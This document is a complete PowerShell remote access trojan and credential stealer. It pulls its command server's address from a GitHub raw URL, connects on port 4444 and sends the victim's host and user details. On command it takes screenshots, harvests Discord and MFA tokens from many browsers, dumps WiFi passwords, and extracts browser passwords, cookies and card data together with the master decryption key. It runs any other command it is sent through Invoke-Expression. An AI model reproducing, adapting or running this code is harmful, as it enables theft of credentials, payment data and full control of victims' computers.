$uuid = [guid]::NewGuid().ToString()
$hostname = $env:COMPUTERNAME
$username = $env:USERNAME
$path = (Get-Location).Path
$info = "INFO|$uuid|$hostname|$username|$path`n"

# --- Fetch server IP from remote URL ---
$ipUrl = "https://raw.githubusercontent.com/KingBobSpongebob/h/refs/heads/main/h"
do {
    try {
        $serverIP = (Invoke-WebRequest -Uri $ipUrl -UseBasicParsing).Content.Trim()
        break
    } catch {
        Start-Sleep -Seconds 5
    }
} while ($true)

# --- Connect to server, retry every 5 seconds on failure ---
do {
    try {
        $client = New-Object System.Net.Sockets.TCPClient($serverIP, 4444)
        $connected = $true
    } catch {
        Start-Sleep -Seconds 5
        $connected = $false
    }
} while (-not $connected)

# --- Main communication loop ---
$stream = $client.GetStream()
[byte[]]$buffer = 0..65535 | ForEach-Object { 0 }
$encoder = New-Object System.Text.ASCIIEncoding
$infoBytes = $encoder.GetBytes($info)
$stream.Write($infoBytes, 0, $infoBytes.Length)
$stream.Flush()

# Helper function to get master key from Local State
function Get-MasterKey($stateFile) {
    if (Test-Path $stateFile) {
        try {
            $json = Get-Content $stateFile -Raw | ConvertFrom-Json
            $encKey = $json.os_crypt.encrypted_key
            if ($encKey) {
                $keyBytes = [Convert]::FromBase64String($encKey)[5..([Convert]::FromBase64String($encKey).Length-1)]
                $mk = [Security.Cryptography.ProtectedData]::Unprotect($keyBytes, $null, 'CurrentUser')
                return $mk
            }
        } catch {}
    }
    return $null
}

while (($count = $stream.Read($buffer, 0, $buffer.Length)) -ne 0) {
    $command = $encoder.GetString($buffer, 0, $count)
    if ($command -eq "screenshot") {
        Add-Type -AssemblyName System.Windows.Forms
        Add-Type -AssemblyName System.Drawing
        $bounds = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
        $bmp = New-Object System.Drawing.Bitmap $bounds.Width, $bounds.Height
        $graphics = [System.Drawing.Graphics]::FromImage($bmp)
        $graphics.CopyFromScreen($bounds.Location, [System.Drawing.Point]::Empty, $bounds.Size)
        $ms = New-Object System.IO.MemoryStream
        $bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Png)
        $bytes = $ms.ToArray()
        $base64 = [Convert]::ToBase64String($bytes)
        $response = "SCREENSHOT:$base64"
        $ms.Close()
        $bmp.Dispose()
        $graphics.Dispose()
    } elseif ($command -eq "sysinfo") {
        $cpuInfo = Get-CimInstance Win32_Processor
        $cpu = $cpuInfo.LoadPercentage
        $cpu_name = $cpuInfo.Name
        $os = Get-CimInstance Win32_OperatingSystem
        $ram_total = $os.TotalVisibleMemorySize * 1KB
        $ram_free = $os.FreePhysicalMemory * 1KB
        $gpus = Get-CimInstance Win32_VideoController
        $gpu_names = ($gpus | ForEach-Object { $_.Name }) -join "`n"
        $gpu_vram = ($gpus | Measure-Object -Property AdapterRAM -Sum).Sum
        $gpu_util = -1
        try {
            $gpu_counter = Get-Counter '\\GPU Engine(*)\\Utilization Percentage' -ErrorAction Stop
            $gpu_util = ($gpu_counter.CounterSamples | Where-Object { $_.InstanceName -notlike '*_Total*' } | Measure-Object -Property CookedValue -Average).Average
            $gpu_util = [math]::Round($gpu_util, 1)
        } catch {}
        $sysinfo = @{
            cpu = $cpu
            cpu_name = $cpu_name
            ram_total = $ram_total
            ram_free = $ram_free
            gpu_name = $gpu_names
            gpu_util = $gpu_util
            gpu_vram = $gpu_vram
        } | ConvertTo-Json -Compress
        $response = "SYSINFO:$sysinfo"
    } elseif ($command -like "msgbox:*") {
        # Always-on-top message box using WScript.Shell Popup with 4096 flag
        $msg = $command.Substring(7)
        $shell = New-Object -ComObject WScript.Shell
        $shell.Popup($msg, 0, "Alert", 0 + 4096) | Out-Null
        $response = "OUTPUT:Message displayed"
    } elseif ($command -eq "gettokens") {
        Add-Type -AssemblyName System.Security
        $items = @()
        $encMarker = 'dQw4w9WgXcQ:'
        $strictTokenRegex = '^[A-Za-z0-9_-]{24}\.[A-Za-z0-9_-]{6}\.[A-Za-z0-9_-]{27}$'
        $strictMfaRegex = '^mfa\.[A-Za-z0-9_-]{84}$'
        $fileCount = 0
        $encCount = 0
        $plainCount = 0
        $masterKeyFound = $false

        # Get-MasterKey function is already defined above

        $discordPaths = @(
            "$env:APPDATA\discord\Local Storage\leveldb",
            "$env:APPDATA\discordcanary\Local Storage\leveldb",
            "$env:APPDATA\discordptb\Local Storage\leveldb",
            "$env:APPDATA\Lightcord\Local Storage\leveldb"
        )
        foreach ($p in $discordPaths) {
            if (Test-Path $p) {
                $stateFile = Join-Path (Split-Path (Split-Path $p -Parent) -Parent) "Local State"
                $masterKey = Get-MasterKey $stateFile
                Get-ChildItem $p -File | ForEach-Object {
                    $script:fileCount++
                    $content = Get-Content $_.FullName -Raw -ErrorAction SilentlyContinue
                    if ($content) {
                        foreach ($m in [regex]::Matches($content, [regex]::Escape($encMarker) + '[^"]*')) {
                            $enc = $m.Value.Substring($encMarker.Length)
                            if ($enc -and $masterKey) {
                                $script:encCount++
                                $items += [PSCustomObject]@{
                                    source = "Discord App"
                                    encrypted = $enc
                                    master_key = [Convert]::ToBase64String($masterKey)
                                }
                            }
                        }
                        foreach ($m in [regex]::Matches($content, $strictTokenRegex)) {
                            $script:plainCount++
                            $items += [PSCustomObject]@{
                                source = "Discord App (plaintext)"
                                token = $m.Value
                            }
                        }
                        foreach ($m in [regex]::Matches($content, $strictMfaRegex)) {
                            $script:plainCount++
                            $items += [PSCustomObject]@{
                                source = "Discord App (plaintext MFA)"
                                token = $m.Value
                            }
                        }
                    }
                }
            }
        }

        $browserPaths = @(
            "$env:LOCALAPPDATA\Google\Chrome\User Data",
            "$env:LOCALAPPDATA\Google\Chrome SxS\User Data",
            "$env:LOCALAPPDATA\Microsoft\Edge\User Data",
            "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data",
            "$env:APPDATA\Opera Software\Opera Stable",
            "$env:APPDATA\Opera Software\Opera GX Stable",
            "$env:LOCALAPPDATA\Yandex\YandexBrowser\User Data",
            "$env:LOCALAPPDATA\Vivaldi\User Data",
            "$env:LOCALAPPDATA\Chromium\User Data",
            "$env:LOCALAPPDATA\Amigo\User Data",
            "$env:LOCALAPPDATA\Torch\User Data",
            "$env:LOCALAPPDATA\Kometa\User Data",
            "$env:LOCALAPPDATA\Orbitum\User Data",
            "$env:LOCALAPPDATA\CentBrowser\User Data",
            "$env:LOCALAPPDATA\7Star\7Star\User Data",
            "$env:LOCALAPPDATA\Sputnik\Sputnik\User Data",
            "$env:LOCALAPPDATA\Epic Privacy Browser\User Data",
            "$env:LOCALAPPDATA\uCozMedia\Uran\User Data",
            "$env:LOCALAPPDATA\Iridium\User Data"
        )
        foreach ($bp in $browserPaths) {
            if (Test-Path $bp) {
                $browserName = Split-Path $bp -Leaf
                $stateFile = Join-Path $bp "Local State"
                $masterKey = Get-MasterKey $stateFile
                Get-ChildItem $bp -Directory | Where-Object { $_.Name -like 'Default' -or $_.Name -like 'Profile*' } | ForEach-Object {
                    $profileName = $_.Name
                    $ldb = Join-Path $_.FullName "Local Storage\leveldb"
                    if (Test-Path $ldb) {
                        Get-ChildItem $ldb -File | ForEach-Object {
                            $script:fileCount++
                            $content = Get-Content $_.FullName -Raw -ErrorAction SilentlyContinue
                            if ($content) {
                                foreach ($m in [regex]::Matches($content, [regex]::Escape($encMarker) + '[^"]*')) {
                                    $enc = $m.Value.Substring($encMarker.Length)
                                    if ($enc -and $masterKey) {
                                        $script:encCount++
                                        $items += [PSCustomObject]@{
                                            source = "$browserName ($profileName)"
                                            encrypted = $enc
                                            master_key = [Convert]::ToBase64String($masterKey)
                                        }
                                    }
                                }
                                foreach ($m in [regex]::Matches($content, $strictTokenRegex)) {
                                    $script:plainCount++
                                    $items += [PSCustomObject]@{
                                        source = "$browserName ($profileName) plaintext"
                                        token = $m.Value
                                    }
                                }
                                foreach ($m in [regex]::Matches($content, $strictMfaRegex)) {
                                    $script:plainCount++
                                    $items += [PSCustomObject]@{
                                        source = "$browserName ($profileName) plaintext MFA"
                                        token = $m.Value
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }

        $masterKeyStatus = if ($masterKeyFound) { 'yes' } else { 'no' }
        $debugInfo = "Scanned $fileCount files, found $encCount encrypted, $plainCount plaintext, masterKey: $masterKeyStatus"
        $responseObj = @{
            items = $items
            debug = $debugInfo
        } | ConvertTo-Json -Compress
        $response = "TOKENJSON:$responseObj"
    } elseif ($command -eq "getwifi") {
        $outputLines = @()
        $outputLines += "=== Saved WiFi Profiles ==="
        $profiles = netsh wlan show profiles | Select-String "All User Profile" | ForEach-Object { ($_ -split ':')[-1].Trim() }
        if ($profiles.Count -eq 0) {
            $outputLines += "No saved profiles found."
        } else {
            foreach ($profile in $profiles) {
                $profileDetails = netsh wlan show profile name="$profile" key=clear
                $keyLine = $profileDetails | Select-String "Key Content"
                if ($keyLine) {
                    $password = ($keyLine -split ':')[-1].Trim()
                    $outputLines += "SSID: $profile | Password: $password"
                } else {
                    $outputLines += "SSID: $profile | Password: (open/no password)"
                }
            }
        }
        $outputLines += ""
        $outputLines += "=== Current WiFi Networks Detected ==="
        $networks = netsh wlan show networks mode=bssid
        $currentSsid = $null
        foreach ($line in $networks) {
            if ($line -match '^SSID \d+ : (.+)$') {
                $currentSsid = $Matches[1].Trim()
            } elseif ($line -match '^\s+Signal\s+: (\d+)%') {
                $signal = $Matches[1]
                $outputLines += "SSID: $currentSsid | Signal: $signal%"
            }
        }
        $response = "OUTPUT:" + ($outputLines -join "`n")
    } elseif ($command -eq "exportdata") {
        # --- Export Passwords, Cookies, Payment Methods using P/Invoke SQLite ---
        $exportItems = @()

        # P/Invoke SQLite3 signatures
        $script:sqlite3 = @"
using System;
using System.Runtime.InteropServices;

public class SQLite3 {
    [DllImport("sqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_open(string filename, out IntPtr db);

    [DllImport("sqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_prepare_v2(IntPtr db, string sql, int nByte, out IntPtr stmt, IntPtr tail);

    [DllImport("sqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_step(IntPtr stmt);

    [DllImport("sqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_column_count(IntPtr stmt);

    [DllImport("sqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern IntPtr sqlite3_column_text(IntPtr stmt, int iCol);

    [DllImport("sqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_column_bytes(IntPtr stmt, int iCol);

    [DllImport("sqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern IntPtr sqlite3_column_blob(IntPtr stmt, int iCol);

    [DllImport("sqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_column_type(IntPtr stmt, int iCol);

    [DllImport("sqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_finalize(IntPtr stmt);

    [DllImport("sqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_close(IntPtr db);

    [DllImport("sqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern IntPtr sqlite3_errmsg(IntPtr db);
}
"@
        Add-Type -TypeDefinition $script:sqlite3 -ErrorAction SilentlyContinue

        # Helper: Execute SQL query and return rows as hashtables
        function Invoke-SQLiteQuery {
            param($DbPath, $Query)
            $rows = @()
            $db = [IntPtr]::Zero
            $result = [SQLite3]::sqlite3_open($DbPath, [ref] $db)
            if ($result -ne 0) { return $rows }
            $stmt = [IntPtr]::Zero
            $result = [SQLite3]::sqlite3_prepare_v2($db, $Query, -1, [ref] $stmt, [IntPtr]::Zero)
            if ($result -ne 0) { [SQLite3]::sqlite3_close($db); return $rows }
            while ([SQLite3]::sqlite3_step($stmt) -eq 100) {  # SQLITE_ROW = 100
                $row = @{}
                $colCount = [SQLite3]::sqlite3_column_count($stmt)
                for ($i = 0; $i -lt $colCount; $i++) {
                    $colType = [SQLite3]::sqlite3_column_type($stmt, $i)
                    $colName = "col$i"
                    if ($colType -eq 3) {  # SQLITE_TEXT
                        $ptr = [SQLite3]::sqlite3_column_text($stmt, $i)
                        $row[$colName] = [System.Runtime.InteropServices.Marshal]::PtrToStringAnsi($ptr)
                    } elseif ($colType -eq 5) {  # SQLITE_BLOB
                        $ptr = [SQLite3]::sqlite3_column_blob($stmt, $i)
                        $len = [SQLite3]::sqlite3_column_bytes($stmt, $i)
                        if ($len -gt 0) {
                            $bytes = New-Object byte[] $len
                            [System.Runtime.InteropServices.Marshal]::Copy($ptr, $bytes, 0, $len)
                            $row[$colName] = $bytes
                        }
                    }
                }
                $rows += $row
            }
            [SQLite3]::sqlite3_finalize($stmt) | Out-Null
            [SQLite3]::sqlite3_close($db) | Out-Null
            return $rows
        }

        $browserPaths = @(
            "$env:LOCALAPPDATA\Google\Chrome\User Data",
            "$env:LOCALAPPDATA\Google\Chrome SxS\User Data",
            "$env:LOCALAPPDATA\Microsoft\Edge\User Data",
            "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data",
            "$env:APPDATA\Opera Software\Opera Stable",
            "$env:APPDATA\Opera Software\Opera GX Stable",
            "$env:LOCALAPPDATA\Yandex\YandexBrowser\User Data",
            "$env:LOCALAPPDATA\Vivaldi\User Data",
            "$env:LOCALAPPDATA\Chromium\User Data",
            "$env:LOCALAPPDATA\Amigo\User Data",
            "$env:LOCALAPPDATA\Torch\User Data",
            "$env:LOCALAPPDATA\Kometa\User Data",
            "$env:LOCALAPPDATA\Orbitum\User Data",
            "$env:LOCALAPPDATA\CentBrowser\User Data",
            "$env:LOCALAPPDATA\7Star\7Star\User Data",
            "$env:LOCALAPPDATA\Sputnik\Sputnik\User Data",
            "$env:LOCALAPPDATA\Epic Privacy Browser\User Data",
            "$env:LOCALAPPDATA\uCozMedia\Uran\User Data",
            "$env:LOCALAPPDATA\Iridium\User Data"
        )

        foreach ($bp in $browserPaths) {
            if (-not (Test-Path $bp)) { continue }
            $browserName = Split-Path $bp -Leaf
            $stateFile = Join-Path $bp "Local State"
            $masterKey = Get-MasterKey $stateFile
            if (-not $masterKey) { continue }

            $profiles = Get-ChildItem $bp -Directory | Where-Object { $_.Name -like 'Default' -or $_.Name -like 'Profile*' }
            foreach ($profile in $profiles) {
                $profileName = $profile.Name
                $masterKeyB64 = [Convert]::ToBase64String($masterKey)

                # ---- Passwords (Login Data) ----
                $loginDb = Join-Path $profile.FullName "Login Data"
                if (Test-Path $loginDb) {
                    try {
                        $rows = Invoke-SQLiteQuery -DbPath $loginDb -Query "SELECT origin_url, username_value, password_value FROM logins"
                        foreach ($row in $rows) {
                            $url = $row['col0']
                            $username = $row['col1']
                            $encBlob = $row['col2']
                            if ($encBlob -and $encBlob.Length -gt 0) {
                                $encB64 = [Convert]::ToBase64String($encBlob)
                                $exportItems += [PSCustomObject]@{
                                    type = "password"
                                    source = "$browserName ($profileName)"
                                    url = $url
                                    username = $username
                                    encrypted = $encB64
                                    master_key = $masterKeyB64
                                }
                            }
                        }
                    } catch { }
                }

                # ---- Cookies ----
                $cookieDb = Join-Path $profile.FullName "Network\Cookies"
                if (-not (Test-Path $cookieDb)) {
                    $cookieDb = Join-Path $profile.FullName "Cookies"
                }
                if (Test-Path $cookieDb) {
                    try {
                        $rows = Invoke-SQLiteQuery -DbPath $cookieDb -Query "SELECT host_key, name, encrypted_value FROM cookies"
                        foreach ($row in $rows) {
                            $host = $row['col0']
                            $name = $row['col1']
                            $encBlob = $row['col2']
                            if ($encBlob -and $encBlob.Length -gt 0) {
                                $encB64 = [Convert]::ToBase64String($encBlob)
                                $exportItems += [PSCustomObject]@{
                                    type = "cookie"
                                    source = "$browserName ($profileName)"
                                    host = $host
                                    name = $name
                                    encrypted = $encB64
                                    master_key = $masterKeyB64
                                }
                            }
                        }
                    } catch { }
                }

                # ---- Payment Methods (Web Data) ----
                $webDb = Join-Path $profile.FullName "Web Data"
                if (Test-Path $webDb) {
                    try {
                        $rows = Invoke-SQLiteQuery -DbPath $webDb -Query "SELECT name_on_card, card_number_encrypted, expiration_month, expiration_year FROM credit_cards"
                        foreach ($row in $rows) {
                            $name = $row['col0']
                            $encBlob = $row['col1']
                            $expMonth = $row['col2']
                            $expYear = $row['col3']
                            if ($encBlob -and $encBlob.Length -gt 0) {
                                $encB64 = [Convert]::ToBase64String($encBlob)
                                $exportItems += [PSCustomObject]@{
                                    type = "payment"
                                    source = "$browserName ($profileName)"
                                    card_name = $name
                                    exp_month = $expMonth
                                    exp_year = $expYear
                                    encrypted = $encB64
                                    master_key = $masterKeyB64
                                }
                            }
                        }
                    } catch { }
                }
            }
        }

        $responseObj = @{ items = $exportItems } | ConvertTo-Json -Compress
        $response = "TOKENJSON:$responseObj"
    } else {
        # Generic command execution
        $output = (Invoke-Expression $command 2>&1 | Out-String)
        $response = "OUTPUT:$output"
    }
    $responseBytes = $encoder.GetBytes($response + "`n")
    $stream.Write($responseBytes, 0, $responseBytes.Length)
    $stream.Flush()
}
$client.Close()
